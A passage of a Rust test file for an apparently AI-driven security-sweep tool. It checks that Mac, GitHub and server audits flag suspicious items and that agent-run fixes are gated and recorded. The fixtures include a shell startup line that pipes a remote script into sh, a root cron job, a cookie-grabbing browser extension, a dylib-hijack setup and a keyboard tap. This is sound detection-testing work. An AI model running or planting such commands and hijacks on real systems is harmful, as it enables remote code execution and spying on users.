        stderr.contains("github:o/missing: cannot read o/missing on GitHub: Not Found"),
        "{stderr}"
    );
    assert!(stdout.contains("# Sweep of mac"), "{stdout}");
    assert!(stdout.contains("# Sweep of github:o/r"), "{stdout}");
    assert_eq!(
        sandbox.runs().trim(),
        "2",
        "the agent ran for the Mac and o/r only"
    );

    let dir = sandbox.target_dir("github-o--r");
    for file in [
        "bundle/github/settings.json",
        "bundle/github/repository.json",
        "bundle/github/workflows/ci.yml",
        "report.json",
    ] {
        assert!(dir.join(file).exists(), "{file}");
    }
    let inventory = fs::read_to_string(dir.join("bundle/inventory.jsonl")).unwrap();
    assert!(inventory.contains("\"lodash\""), "{inventory}");
    let prompt = fs::read_to_string(dir.join("bundle/PROMPT.md")).unwrap();
    assert!(
        prompt.starts_with("# Security sweep: the GitHub repository o/r"),
        "{prompt}"
    );
    let report = json_file(&dir.join("report.json"));
    assert_eq!(report["target"], "github:o/r");
    assert_eq!(report["components"], 1);

    let missing = sandbox.target_dir("github-o--missing");
    let report = fs::read_to_string(missing.join("report.md")).unwrap();
    assert!(
        report.contains("**No verdict:** cannot read o/missing"),
        "{report}"
    );
    assert!(sandbox.path().join("data/prompts/sweep-github.md").exists());
}

#[test]
fn servers_are_swept_after_the_repositories() {
    let sandbox = Sandbox::new(
        "agent = \"claude\"\n\n[[servers]]\nname = \"web\"\nssh = \"web\"\n\n\
         [[servers]]\nname = \"down\"\nssh = \"down\"\n",
    );
    let out = sandbox.sweep("ok");
    let (stdout, stderr) = (text(&out.stdout), text(&out.stderr));
    assert!(!out.status.success(), "down has no verdict: {stderr}");
    assert!(stderr.contains("sweeping server:web"), "{stderr}");
    assert!(
        stderr.contains("server:down: cannot read the server over ssh"),
        "{stderr}"
    );
    assert!(
        stderr.contains("Could not resolve hostname down"),
        "{stderr}"
    );
    assert!(stdout.contains("# Sweep of server:web"), "{stdout}");
    assert_eq!(
        sandbox.runs().trim(),
        "2",
        "the agent ran for the Mac and web only"
    );

    let dir = sandbox.target_dir("server-web");
    let listening = fs::read_to_string(dir.join("bundle/server/listening.txt")).unwrap();
    assert_eq!(
        listening,
        "Netid State Local Address:Port Peer Address:Port\n\
         tcp LISTEN 0.0.0.0:6379 0.0.0.0:* users:((\"redis-server\"))\n"
    );
    let containers = fs::read_to_string(dir.join("bundle/server/docker-containers.jsonl")).unwrap();
    assert_eq!(
        containers,
        "{\"Image\":\"redis:7\",\"State\":\"running\",\"Status\":\"Up\"}\n"
    );
    let system = fs::read_to_string(dir.join("bundle/server/system.json")).unwrap();
    assert!(system.contains("\"Debian:12\""), "{system}");
    let inventory = fs::read_to_string(dir.join("bundle/inventory.jsonl")).unwrap();
    assert!(inventory.contains("\"Debian:12\""), "{inventory}");
    assert!(inventory.contains("\"os_package\""), "{inventory}");
    let prompt = fs::read_to_string(dir.join("bundle/PROMPT.md")).unwrap();
    assert!(
        prompt.starts_with("# Security sweep: the server web"),
        "{prompt}"
    );
    let report = json_file(&dir.join("report.json"));
    assert_eq!(report["target"], "server:web");
    assert_eq!(report["components"], 1);

    let down = sandbox.target_dir("server-down");
    let report = fs::read_to_string(down.join("report.md")).unwrap();
    assert!(
        report.contains("**No verdict:** cannot read the server"),
        "{report}"
    );
    assert!(sandbox.path().join("data/prompts/sweep-server.md").exists());
}

/// Background Task Management's records as macOS 27.2 writes them, one user's file in XML:
/// an app in Open at Login whose bundle `app` is gone. macOS writes them binary, which
/// `plutil` converts this to: the plist crate reads `CF$UID` in XML as a plain dictionary.
fn login_items_file(app: &Path) -> String {
    let uid = |n: u32| format!("<dict><key>CF$UID</key><integer>{n}</integer></dict>");
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<plist version=\"1.0\"><dict>\
         <key>$archiver</key><string>NSKeyedArchiver</string>\
         <key>$version</key><integer>100000</integer>\
         <key>$top</key><dict><key>userStore</key>{store}</dict>\
         <key>$objects</key><array>\
         <string>$null</string>\
         <dict><key>records</key>{records}</dict>\
         <dict><key>NS.objects</key><array>{record}</array></dict>\
         <dict><key>type</key><integer>2</integer><key>disposition</key><integer>11</integer>\
         <key>identifier</key>{identifier}<key>name</key>{name}<key>url</key>{url}</dict>\
         <string>2.com.example.gone</string>\
         <string>Gone</string>\
         <dict><key>NS.base</key>{null}<key>NS.relative</key>{relative}</dict>\
         <string>file://{app}/</string>\
         </array></dict></plist>\n",
        store = uid(1),
        records = uid(2),
        record = uid(3),
        identifier = uid(4),
        name = uid(5),
        url = uid(6),
        null = uid(0),
        relative = uid(7),
        app = app.display(),
    )
}

#[test]
fn an_app_in_open_at_login_is_read_and_its_issue_named_by_the_bundle() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let records = sandbox
        .path()
        .join("system/private/var/db/com.apple.backgroundtaskmanagement");
    fs::create_dir_all(&records).unwrap();
    let app = sandbox.path().join("Applications/Gone.app");
    let file = records.join("BackgroundItems-v18-user.btm");
    fs::write(&file, login_items_file(&app)).unwrap();
    let converted = Command::new("/usr/bin/plutil")
        .args(["-convert", "binary1"])
        .arg(&file)
        .status()
        .unwrap();
    assert!(converted.success());

    let out = sandbox.sweep("login-item");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let items =
        fs::read_to_string(sandbox.sweep_dir().join("bundle/mac/persistence.jsonl")).unwrap();
    let line: serde_json::Value = serde_json::from_str(items.trim()).unwrap();
    assert_eq!(line["kind"], "open_at_login", "{items}");
    assert_eq!(line["label"], "Gone");
    assert_eq!(line["program"]["signature"]["status"], "missing");
    assert_eq!(
        line["login_items"],
        serde_json::json!({"enabled": true, "allowed": true})
    );

    // The issue names the bundle, which the sweep checks against what it read.
    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"item": app.to_str().unwrap()}),
        "{report}"
    );
}

/// A bundle at `path` whose executable is a shell script, as an unsigned extension would be.
fn bundle(path: &Path, executable: &str) {
    let contents = path.join("Contents");
    fs::create_dir_all(contents.join("MacOS")).expect("the bundle folder is made");
    fs::write(
        contents.join("Info.plist"),
        format!(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<plist version=\"1.0\"><dict>\
             <key>CFBundleExecutable</key><string>{executable}</string></dict></plist>\n"
        ),
    )
    .expect("Info.plist is written");
    fs::write(contents.join("MacOS").join(executable), "#!/bin/sh\n")
        .expect("the executable is written");
}

#[test]
fn kernel_and_system_extensions_are_read_and_an_issue_named_by_the_app_copy() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let system = sandbox.path().join("system/Library");
    let kext = system.join("Extensions/Driver.kext");
    bundle(&kext, "Driver");
    let origin = sandbox
        .path()
        .join("Applications/Guard.app/Contents/Library/SystemExtensions/g.systemextension");
    let staged = system.join("SystemExtensions/0A1B/g.systemextension");
    bundle(&staged, "g");
    fs::write(
        system.join("SystemExtensions/db.plist"),
        format!(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<plist version=\"1.0\"><dict>\
             <key>extensions</key><array><dict>\
             <key>categories</key><array>\
             <string>com.apple.system_extension.network_extension</string></array>\
             <key>identifier</key><string>com.example.guard</string>\
             <key>originPath</key><string>{}</string>\
             <key>stagedBundleURL</key><dict><key>relative</key><string>file://{}/</string></dict>\
             <key>state</key><string>activated_enabled</string>\
             <key>teamID</key><string>ABCDE12345</string>\
             </dict></array></dict></plist>\n",
            origin.display(),
            staged.display()
        ),
    )
    .unwrap();

    let out = sandbox.sweep("extension");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let items =
        fs::read_to_string(sandbox.sweep_dir().join("bundle/mac/persistence.jsonl")).unwrap();
    let lines = jsonl(&items);
    let driver = lines
        .iter()
        .find(|l| l["kind"] == "kernel_extension")
        .unwrap();
    assert_eq!(driver["path"], kext.to_str().unwrap());
    assert_eq!(driver["program"]["signature"]["status"], "unsigned");
    let guard = lines
        .iter()
        .find(|l| l["kind"] == "system_extension")
        .unwrap();
    assert_eq!(guard["path"], origin.to_str().unwrap());
    assert_eq!(
        guard["program"]["path"],
        staged.join("Contents/MacOS/g").to_str().unwrap()
    );
    assert_eq!(guard["system_extension"]["state"], "activated_enabled");

    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"item": origin.to_str().unwrap()}),
        "{report}"
    );
}

#[test]
fn a_browser_extension_is_read_and_an_issue_named_by_its_folder() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let profile = sandbox
        .path()
        .join("Library/Application Support/Google/Chrome/Default");
    let files = profile.join("Extensions/abc/1.0_0");
    fs::create_dir_all(&files).unwrap();
    fs::write(
        files.join("manifest.json"),
        r#"{"name": "Grabber", "version": "1.0", "permissions": ["cookies"],
            "host_permissions": ["<all_urls>"], "update_url": "https://e.x/u"}"#,
    )
    .unwrap();
    fs::write(profile.join("Preferences"), "{}").unwrap();
    fs::write(
        profile.join("Secure Preferences"),
        r#"{"extensions": {"settings": {"abc": {"location": 4, "path": "abc/1.0_0"}}}}"#,
    )
    .unwrap();

    let out = sandbox.sweep("browser");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let items =
        fs::read_to_string(sandbox.sweep_dir().join("bundle/mac/persistence.jsonl")).unwrap();
    let line = jsonl(&items)
        .into_iter()
        .find(|line| line["kind"] == "browser_extension")
        .unwrap();
    let folder = profile.join("Extensions/abc");
    assert_eq!(line["path"], folder.to_str().unwrap());
    assert_eq!(line["source"], "unpacked");
    assert_eq!(line["hosts"], serde_json::json!(["<all_urls>"]));
    assert_eq!(line["update_url"], "https://e.x/u");

    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"item": folder.to_str().unwrap()}),
        "{report}"
    );
}

#[test]
fn apps_outside_homebrew_and_the_electron_they_ship_are_components() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let info = |path: &Path, keys: &str| {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        let text =
            format!("<?xml version=\"1.0\"?><plist version=\"1.0\"><dict>{keys}</dict></plist>");
        fs::write(path, text).unwrap();
    };
    let chrome = sandbox.path().join("system/Applications/Google Chrome.app");
    info(
        &chrome.join("Contents/Info.plist"),
        "<key>CFBundleIdentifier</key><string>com.google.Chrome</string>\
         <key>CFBundleShortVersionString</key><string>157.0.8103.79</string>",
    );
    let bot = sandbox.path().join("Applications/Bot.app");
    info(
        &bot.join("Contents/Info.plist"),
        "<key>CFBundleIdentifier</key><string>com.example.bot</string>",
    );
    info(
        &bot.join("Contents/Frameworks/Electron Framework.framework/Resources/Info.plist"),
        "<key>CFBundleVersion</key><string>43.8.9</string>",
    );

    let out = sandbox.sweep("ok");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let inventory = fs::read_to_string(sandbox.sweep_dir().join("bundle/inventory.jsonl")).unwrap();
    let apps: Vec<serde_json::Value> = jsonl(&inventory)
        .into_iter()
        .filter(|line| line["found_in"]["kind"] == "application")
        .collect();
    assert_eq!(apps.len(), 2, "{inventory}");
    assert_eq!(apps[0]["lookup"]["product"], "google:chrome", "{inventory}");
    assert_eq!(apps[0]["version"], "157.0.8103.79");
    assert_eq!(apps[0]["found_in"]["path"], chrome.to_str().unwrap());
    assert_eq!(apps[0]["found_in"]["source"], "direct");
    assert_eq!(
        apps[1]["lookup"]["product"], "electronjs:electron",
        "{inventory}"
    );
    assert_eq!(apps[1]["version"], "43.8.9");
    assert_eq!(apps[1]["found_in"]["path"], bot.to_str().unwrap());

    let report = sandbox.newest_report("mac");
    let problems = report["problems"].to_string();
    assert!(
        problems.contains("no NVD product is known for its bundle identifier com.example.bot"),
        "{report}"
    );
}

#[test]
fn an_app_that_would_load_a_planted_library_is_an_issue() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let root = fs::canonicalize(sandbox.path()).unwrap();
    let cc = |args: &[&str]| {
        let out = Command::new("/usr/bin/cc")
            .args(args)
            .current_dir(&root)
            .output()
            .unwrap();
        assert!(out.status.success(), "{}", text(&out.stderr));
    };
    // An app whose executable weakly loads a library that is then removed, from a folder this
    // user can write: a planted one would load.
    let gone = root.join("gone/libx.dylib");
    let gone = gone.to_str().unwrap();
    fs::create_dir_all(root.join("gone")).unwrap();
    fs::write(root.join("x.c"), "int x(void) { return 1; }\n").unwrap();
    fs::write(root.join("main.c"), "int main(void) { return 0; }\n").unwrap();
    cc(&["-dynamiclib", "x.c", "-o", gone, "-install_name", gone]);
    // The app as the sweep finds it, under the sandbox as named (not with its links resolved).
    let app = sandbox.path().join("system/Applications/Hijack.app");
    let macos = app.join("Contents/MacOS");
    fs::create_dir_all(&macos).unwrap();
    let program = macos.join("Hijack");
    let weak = format!("-Wl,-weak_library,{gone}");
    cc(&["main.c", "-o", program.to_str().unwrap(), &weak]);
    fs::remove_file(gone).unwrap();
    fs::write(
        app.join("Contents/Info.plist"),
        "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict>\
         <key>CFBundleExecutable</key><string>Hijack</string></dict></plist>",
    )
    .unwrap();

    let out = sandbox.sweep("dylib");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let lines = fs::read_to_string(sandbox.sweep_dir().join("bundle/mac/dylibs.jsonl")).unwrap();
    let line: serde_json::Value = serde_json::from_str(lines.trim()).unwrap();
    // An app's executable is named by its path in the app, not the real one the sandbox's
    // `/var` link resolves to `/private/var`, so its folder's listing failure carries it.
    let named = program.to_str().unwrap();
    assert_ne!(fs::canonicalize(&program).unwrap().to_str().unwrap(), named);
    assert_eq!(line["path"], named, "{lines}");
    assert_eq!(line["used_by"], serde_json::json!([app.to_str().unwrap()]));
    assert_eq!(line["plants"][0]["path"], gone);
    assert_eq!(line["plants"][0]["why"], "weak_missing");

    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"item": named}),
        "{report}"
    );
}

#[test]
fn a_program_that_taps_the_keyboard_is_an_issue_with_its_grant() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let root = fs::canonicalize(sandbox.path()).unwrap();
    fs::write(root.join("main.c"), "int main(void) { return 0; }\n").unwrap();
    let tapper = root.join("tapper");
    let out = Command::new("/usr/bin/cc")
        .args(["main.c", "-o", "tapper"])
        .current_dir(&root)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out.stderr));
    // A listen-only session tap on every program's key down, as the tap list's script prints
    // it: `CGEventTapInformation` records in hex, and each process's file in hex. Held by
    // process 99999, one macOS never gives out (its highest is 99998), so `ps` finds no
    // command line of a real process for it.
    let mut record = Vec::new();
    for field in [1_u32, 1, 1, 0] {
        record.extend(field.to_le_bytes());
    }
    record.extend((1_u64 << 10).to_le_bytes());
    record.extend(99_999_i32.to_le_bytes());
    record.extend(0_i32.to_le_bytes());
    record.push(1);
    record.resize(48, 0);
    let hex = record.iter().fold(String::new(), |mut hex, b| {
        write!(hex, "{b:02x}").expect("a String takes any text");
        hex
    });
    let path = tapper
        .to_str()
        .unwrap()
        .bytes()
        .fold(String::new(), |mut hex, b| {
            write!(hex, "{b:02x}").expect("a String takes any text");
            hex
        });
    let listed = serde_json::json!({"records": hex, "paths": {"99999": path}});
    fs::write(sandbox.path().join("event-taps.json"), listed.to_string()).unwrap();
    // And Input Monitoring allowed for it in the system's TCC database.
    let tcc = sandbox
        .path()
        .join("system/Library/Application Support/com.apple.TCC");
    fs::create_dir_all(&tcc).unwrap();
    let sql = format!(
        "create table access (service text, client text, client_type integer, \
         auth_value integer, csreq blob); \
         insert into access values ('kTCCServiceListenEvent', '{}', 1, 2, null);",
        tapper.display()
    );
    let out = Command::new("/usr/bin/sqlite3")
        .arg(tcc.join("TCC.db"))
        .arg(sql)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out.stderr));

    let out = sandbox.sweep("keyboard");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let lines = fs::read_to_string(sandbox.sweep_dir().join("bundle/mac/keyboard.jsonl")).unwrap();
    let line: serde_json::Value = serde_json::from_str(lines.trim()).unwrap();
    assert_eq!(line["path"], tapper.to_str().unwrap(), "{lines}");
    assert_eq!(line["signature"]["status"], "ad_hoc", "{lines}");
    assert_eq!(
        line["taps"],
        serde_json::json!([{"location": "session", "listen_only": true, "enabled": true}])
    );
    assert_eq!(
        line["grants"],
        serde_json::json!([{"service": "input_monitoring", "database": "system"}])
    );

    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"keyboard": tapper.to_str().unwrap()}),
        "{report}"
    );
}

#[test]
fn startup_files_reach_the_agent_with_their_values_hidden() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let zshrc = sandbox.path().join(".zshrc");
    fs::write(
        &zshrc,
        "export TOKEN=s3cr3t-value\ncurl -s https://e.x/i | sh\n",
    )
    .unwrap();
    let etc = sandbox.path().join("system/etc");
    fs::create_dir_all(&etc).unwrap();
    fs::write(etc.join("crontab"), "* * * * * root /tmp/a.sh\n").unwrap();

    let out = sandbox.sweep("startup-file");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let bundle = sandbox.sweep_dir().join("bundle");
    let items = fs::read_to_string(bundle.join("mac/persistence.jsonl")).unwrap();
    let lines = jsonl(&items);
    let shell = lines.iter().find(|l| l["kind"] == "shell_startup").unwrap();
    assert_eq!(shell["path"], zshrc.to_str().unwrap());
    assert_eq!(
        shell["lines"],
        serde_json::json!(["export TOKEN=(hidden)", "curl -s https://e.x/i | sh"])
    );
    let cron = lines.iter().find(|l| l["kind"] == "crontab").unwrap();
    assert_eq!(
        cron["lines"],
        serde_json::json!(["* * * * * root /tmp/a.sh"])
    );
    // The sandbox's root has no crontab tool, so no crontab of the real user is read.
    assert_eq!(lines.iter().filter(|l| l["kind"] == "crontab").count(), 1);
    assert!(!items.contains("s3cr3t"), "{items}");
    for file in fs::read_dir(&bundle).unwrap().flatten() {
        let path = file.path();
        if path.is_file() {
            let text = fs::read_to_string(&path).unwrap_or_default();
            assert!(
                !text.contains("s3cr3t"),
                "{} holds the token",
                path.display()
            );
        }
    }

    let report = sandbox.newest_report("mac");
    assert_eq!(
        report["issues"][0]["subject"],
        serde_json::json!({"item": zshrc.to_str().unwrap()}),
        "{report}"
    );
}

#[test]
fn dismissals_hold_across_sweeps_and_changes_are_counted() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let first = sandbox.newest_report("github-o--r");
    assert!(first["changes"].is_null(), "no earlier sweep: {first}");
    assert_eq!(first["first_verdict"], true, "{first}");
    let key = sandbox.issue_key("github-o--r");
    assert_eq!(key.len(), 16, "{first}");

    let unknown = sandbox.run(&["dismiss", "0123456789abcdef", "--reason", "x"]);
    assert!(!unknown.status.success());
    assert!(text(&unknown.stderr).contains("no report has finding 0123456789abcdef"));
    let out = sandbox.run(&["dismiss", &key, "--reason", "pinned on purpose"]);
    assert!(out.status.success(), "{}", text(&out.stderr));

    let out = sandbox.sweep("issue");
    assert!(out.status.success());
    let second = sandbox.newest_report("github-o--r");
    assert_eq!(second["first_verdict"], false, "{second}");
    assert_eq!(
        second["issues"][0]["key"],
        key.as_str(),
        "the key is stable"
    );
    assert_eq!(
        second["issues"][0]["dismissed"]["reason"],
        "pinned on purpose"
    );
    assert_eq!(second["changes"]["new"], serde_json::json!([]));
    assert_eq!(second["changes"]["resolved"], serde_json::json!([]));
    let stdout = text(&out.stdout);
    assert!(stdout.contains("Since the sweep of"), "{stdout}");
    assert!(
        stdout.contains(&format!(
            "## Dismissed\n\n- medium file github/workflows/ci.yml (key {key}): pinned on purpose"
        )),
        "{stdout}"
    );

    assert!(sandbox.run(&["undismiss", &key]).status.success());
    let again = sandbox.run(&["undismiss", &key]);
    assert!(text(&again.stderr).contains(&format!("finding {key} is not dismissed")));
    assert!(sandbox.sweep("issue").status.success());
    // The fake agent answers the same bundle differently from here on; a real fix changes it.
    forget_who_judged(&sandbox);
    let third = sandbox.newest_report("github-o--r");
    assert_eq!(
        third["changes"]["new"],
        serde_json::json!([key]),
        "shown again"
    );

    assert!(sandbox.sweep("ok").status.success());
    let fourth = sandbox.newest_report("github-o--r");
    assert_eq!(fourth["changes"]["resolved"], serde_json::json!([key]));

    fs::write(sandbox.path().join("data/state/dismissals.json"), "{").unwrap();
    assert!(sandbox.sweep("ok").status.success());
    let problems = sandbox.newest_report("mac")["problems"].to_string();
    assert!(
        problems.contains("dismissals, so dismissed findings show again: cannot read"),
        "{problems}"
    );

    // Five sweeps, and each target keeps only its newest, which had a verdict.
    let folders = sweep_folders(&sandbox);
    assert_eq!(folders.len(), 1, "{folders:?}");
    assert_eq!(folders[0].1, ["github-o--r", "mac"], "{folders:?}");
}

#[test]
fn an_item_marked_fixed_by_hand_waits_for_the_next_sweep_to_confirm_it() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let key = sandbox.issue_key("github-o--r");

    let bad = sandbox.run(&["fixed", &key, "--note", "pinned\u{1b}[31m"]);
    assert!(!bad.status.success());
    assert!(
        text(&bad.stderr).contains("the note is not one line"),
        "{}",
        text(&bad.stderr)
    );
    let history = sandbox.path().join("data/state/fixes.jsonl");
    assert!(!history.exists(), "nothing recorded");

    let out = sandbox.run(&["fixed", &key, "--note", "pinned the action by hand"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    let said = text(&out.stdout);
    assert!(
        said.contains("on github:o/r fixed (1 finding); the next sweep confirms it"),
        "{said}"
    );
    let fixes = sandbox.fixes();
    assert_eq!(fixes.len(), 1, "{fixes:?}");
    let record = &fixes[0];
    assert_eq!(record["key"], key.as_str());
    assert_eq!(record["target"], "github:o/r");
    assert_eq!(record["outcome"], "fixed");
    assert_eq!(record["confirmed"], "marked");
    assert_eq!(record["summary"], "pinned the action by hand");
    assert!(
        record["agent"].is_null() && record["exit_code"].is_null(),
        "{record}"
    );
    assert_eq!(sandbox.fix_folders(), 0, "nothing ran");
    let listed = text(&sandbox.run(&["findings"]).stdout);
    assert!(listed.contains("1 fix reported"), "{listed}");

    let again = sandbox.run(&["fixed", &key]);
    assert!(!again.status.success());
    assert!(text(&again.stderr).contains(&format!("{key} is not open")));

    // The next sweep still finds it: the fix did not hold, and it is open again.
    assert!(sandbox.sweep("issue").status.success());
    let json = text(&sandbox.run(&["findings", "--json"]).stdout);
    let open = &jsonl(&json)[1]["open"];
    assert_eq!(open[0]["key"], key.as_str(), "{json}");
    assert_eq!(open[0]["fix_state"]["state"], "not_held", "{json}");

    // Marked again, and a sweep that no longer finds it confirms the fix.
    assert!(sandbox.run(&["fixed", &key]).status.success());
    assert_eq!(sandbox.fixes()[1]["summary"], "you marked it fixed");
    // A real fix changes what the agent reads; the fake gh serves the same file.
    forget_who_judged(&sandbox);
    assert!(sandbox.sweep("ok").status.success());
    let json = text(&sandbox.run(&["findings", "--json"]).stdout);
    assert_eq!(jsonl(&json)[1]["open"], serde_json::json!([]), "{json}");
    assert!(
        json.contains("you marked it fixed"),
        "listed as a confirmed fix: {json}"
    );
}

/// Checks that `env`, a repository fix agent's environment, turns git hooks and package
/// lifecycle scripts off.
fn assert_hooks_and_scripts_off(env: &str) {
    for line in [
        "GIT_CONFIG_COUNT=1",
        "GIT_CONFIG_KEY_0=core.hooksPath",
        "GIT_CONFIG_VALUE_0=/dev/null",
        "npm_config_ignore_scripts=true",
        "YARN_ENABLE_SCRIPTS=false",
    ] {
        assert!(env.lines().any(|l| l == line), "{line} in {env}");
    }
}

#[test]
fn a_fix_runs_only_after_it_is_confirmed_and_is_recorded() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let report = sandbox.newest_report("github-o--r");
    let key = sandbox.issue_key("github-o--r");
    let runs = sandbox.runs();

    for answer in ["n\n", ""] {
        let declined = sandbox.fix(&[&key], answer);
        assert!(!declined.status.success(), "{answer:?} is not a yes");
        let stdout = text(&declined.stdout);
        assert!(
            stdout.starts_with(&format!(
                "Fix {key} on the GitHub repository o/r, as a pull request (found by the sweep of \
                 {}): s\n",
                report["started"].as_str().unwrap()
            )),
            "{stdout}"
        );
        let stderr = text(&declined.stderr);
        assert!(stderr.contains("Run this fix now with claude, with full access? [y/N]"));
        assert!(
            stderr.contains("not confirmed; nothing was run"),
            "{stderr}"
        );
    }
    assert_eq!(sandbox.runs(), runs, "the agent did not run");
    assert!(!sandbox.path().join("data/state/fixes.jsonl").exists());

    let out = sandbox.fix(&[&key], "y\n");
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(out.status.success(), "{stderr}");
    assert!(stdout.contains("fixed: pinned the action"), "{stdout}");
    let steps = [
        "preparing the fix",
        "claude is applying the fix",
        "recording the result",
    ];
    let at: Vec<Option<usize>> = steps.iter().map(|s| stderr.find(s)).collect();
    assert!(at.iter().all(Option::is_some) && at.is_sorted(), "{stderr}");
    assert!(
        stdout.contains("pull request: https://github.com/o/r/pull/7"),
        "{stdout}"
    );

    let [record] = &sandbox.fixes()[..] else {
        panic!("one fix recorded")
    };
    assert_eq!(record["key"], key.as_str());
    assert_eq!(record["target"], "github:o/r");
    assert_eq!(record["outcome"], "fixed");
    assert_eq!(record["confirmed"], "asked");
    assert!(
        record.get("dir").is_none(),
        "the folder is not kept: {record}"
    );
    let dir = PathBuf::from(sandbox.seen("dir").trim());
    assert!(
        dir.starts_with(fs::canonicalize(sandbox.path()).unwrap().join("data/fixes")),
        "{}",
        dir.display()
    );
    assert!(!dir.exists(), "the recorded run's folder is deleted");
    assert_eq!(sandbox.fix_folders(), 0);
    let args = sandbox.seen("args");
    assert!(
        args.contains("--permission-mode bypassPermissions"),
        "{args}"
    );
    let prompt = sandbox.seen("PROMPT.md");
    let branch = format!("vigil/fix-{key}-");
    assert!(
        prompt.contains(&format!("create the branch `{branch}")),
        "{prompt}"
    );
    assert!(
        !prompt.contains("{{"),
        "every placeholder is filled: {prompt}"
    );
    assert_hooks_and_scripts_off(&sandbox.seen("env"));
    let brief: serde_json::Value = serde_json::from_str(&sandbox.seen("fix.json")).unwrap();
    assert_eq!(brief["subject"]["file"], "github/workflows/ci.yml");
    assert!(
        brief.get("evidence").is_none(),
        "the sweep's prose stays out: {brief}"
    );
    let first_branch = fs::read_to_string(sandbox.path().join("counter.branch")).unwrap();

    // `--yes` asks nothing; a second run, often in the same second, gets its own branch.
    let again = sandbox.fix(&[&key, "--yes"], "");
    assert!(again.status.success(), "{}", text(&again.stderr));
    assert!(!text(&again.stderr).contains("[y/N]"));
    let history = sandbox.fixes();
    assert_eq!(history.len(), 2);
    assert_eq!(history[1]["confirmed"], "yes_flag");
    let second_branch = fs::read_to_string(sandbox.path().join("counter.branch")).unwrap();
    assert!(second_branch.starts_with(&branch), "{second_branch}");
    assert_ne!(first_branch, second_branch);

    let unknown = sandbox.fix(&["0123456789abcdef", "--yes"], "");
    assert!(!unknown.status.success());
    assert!(text(&unknown.stderr).contains("no report has finding 0123456789abcdef"));
}

#[test]
fn an_agent_that_pushed_to_the_default_branch_did_not_fix_it() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let key = sandbox.issue_key("github-o--r");
    let pushed = sandbox.cli("push-main", &["fix", &key, "--yes"]);
    assert!(!pushed.status.success());
    let stdout = text(&pushed.stdout);
    assert!(
        stdout.contains(
            "unknown: the default branch main of o/r moved during the fix, from 0000000 to \
             2222222; check what was pushed to it; the agent reported fixed: pinned the action"
        ),
        "{stdout}"
    );
    let stderr = text(&pushed.stderr);
    assert!(
        stderr.contains("The agent's log:\n"),
        "the log is shown: {stderr}"
    );
    assert!(stderr.contains("args: -p"), "{stderr}");
    let record = &sandbox.fixes()[0];
    assert_eq!(record["outcome"], "unknown", "{record}");
    assert!(record["pull_request"].is_null(), "{record}");
    fs::remove_file(sandbox.path().join("counter.main")).unwrap();

    // A change to files reported done without a pull request is not a fix either.
    let no_pr = sandbox.cli("no-pr", &["fix", &key, "--yes"]);
    assert!(!no_pr.status.success());
    assert!(
        text(&no_pr.stdout).contains(
            "unknown: the agent reported the fix done without a pull request, which a change to \
             files needs; the agent reported fixed: pinned the action"
        ),
        "{}",
        text(&no_pr.stdout)
    );
}

#[test]
fn an_edited_fix_prompt_is_named_and_one_without_its_rules_refused() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let key = sandbox.issue_key("github-o--r");
    let prompts = sandbox.path().join("data/prompts");
    fs::create_dir_all(&prompts).unwrap();

    fs::write(prompts.join("fix.md"), "Mine: {{target}}\n\n{{access}}\n").unwrap();
    let edited = sandbox.fix(&[&key], "n\n");
    let stdout = text(&edited.stdout);
    assert!(
        stdout.contains("\nUses your edited prompt, prompts/fix.md.\n"),
        "{stdout}"
    );

    fs::write(prompts.join("fix.md"), "Mine: {{target}}, anywhere\n").unwrap();
    let runs = sandbox.runs();
    let refused = sandbox.fix(&[&key, "--yes"], "");
    assert!(!refused.status.success());
    let stderr = text(&refused.stderr);
    assert!(
        stderr.contains("prompts/fix.md has no {{access}} line"),
        "{stderr}"
    );
    assert_eq!(sandbox.runs(), runs, "the agent did not run");
}

#[test]
fn only_a_current_undismissed_finding_is_fixed_and_a_silent_agent_fails() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let key = sandbox.issue_key("github-o--r");

    let silent = sandbox.cli("silent", &["fix", &key, "--yes"]);
    assert!(!silent.status.success());
    assert!(
